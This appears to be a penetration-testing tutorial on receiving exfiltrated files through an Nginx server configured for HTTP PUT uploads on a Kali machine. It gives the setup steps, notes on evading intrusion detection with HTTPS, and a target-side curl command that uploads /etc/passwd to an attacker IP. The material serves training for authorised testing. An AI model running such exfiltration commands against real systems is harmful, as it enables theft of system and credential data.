## Catching Files over HTTP/S (Nginx PUT Server)

### Theory: Why Use HTTP/S & Nginx for Exfiltration?

* **Firewall Friendly & Encrypted:** HTTP and HTTPS are the most common protocols allowed through firewalls. Using HTTPS also encrypts traffic in transit so a client's Intrusion Detection System (IDS) cannot see sensitive loot (such as passwords or config files) moving in plaintext.

* **Why Nginx Instead of Apache or Python `uploadserver`?**
  * Python's `uploadserver` module is great for quick tests, while **Nginx** is usually safer for real penetration tests.
  * **No Accidental Web Shell Execution:** Apache often executes `.php` files automatically if the PHP module is enabled, which creates a security risk if someone uploads a web shell. Nginx does not execute PHP by default.
  * **No Directory Listing by Default:** If a folder has no `index.html`, Apache lists all files inside it by default, exposing your sensitive loot to anyone who visits the URL. Nginx is minimal and blocks directory listing by default.

---

### 1. Create the Upload Directory & Set Permissions (Run on Kali)

**Step 1: Create a dedicated folder to store incoming files**

```bash
sudo mkdir -p /var/www/uploads/SecretUploadDirectory
```

**Step 2: Change folder ownership to `www-data` so Nginx can write files**

```bash
sudo chown -R www-data:www-data /var/www/uploads/SecretUploadDirectory
```

---

### 2. Configure Nginx to Allow HTTP PUT Uploads (Run on Kali)

Create `/etc/nginx/sites-available/upload.conf` with the configuration below to accept HTTP `PUT` requests on port `9001`.

**Configuration (`/etc/nginx/sites-available/upload.conf`):**

```nginx
server {
    listen 9001;

    location /SecretUploadDirectory/ {
        root    /var/www/uploads;
        dav_methods PUT;
    }
}
```

---

### 3. Enable the Site & Restart Nginx (Run on Kali)

**Step 1: Link the config file to `sites-enabled`**

```bash
sudo ln -s /etc/nginx/sites-available/upload.conf /etc/nginx/sites-enabled/
```

**Step 2: Restart the Nginx service**

```bash
sudo systemctl restart nginx.service
```

---

### 4. Troubleshooting: Port 80 Already in Use (Run on Kali)

If Nginx fails to start because another service is already using port `80`, check the error log and remove the default Nginx site.

**Step 1: View the last lines of the Nginx error log**

```bash
tail -2 /var/log/nginx/error.log
```

**Step 2: Check which process is listening on port `80`**

```bash
ss -lnpt | grep 80
```

**Step 3: Remove the default Nginx site binding to port `80`**

```bash
sudo rm /etc/nginx/sites-enabled/default
```

**Step 4: Restart Nginx again**

```bash
sudo systemctl restart nginx.service
```

---

### 5. Upload Files from the Target Using `curl` (`PUT` Request — Run on Target)

Use `curl -T` (transfer file) on the target machine to send a file to your Nginx server via HTTP `PUT`.

**Command:**

```bash
curl -T /etc/passwd [http://10.10.17.197:9001/SecretUploadDirectory/users.txt](http://10.10.17.197:9001/SecretUploadDirectory/users.txt)
```

**Verify on Kali that the file arrived:**

```bash
sudo tail -1 /var/www/uploads/SecretUploadDirectory/users.txt
```

> **Security Check:** Open `http://10.10.17.197:9001/SecretUploadDirectory/` in a browser to confirm directory listing is disabled—it should return a `403 Forbidden` or `404 Not Found` error instead of showing your uploaded files.
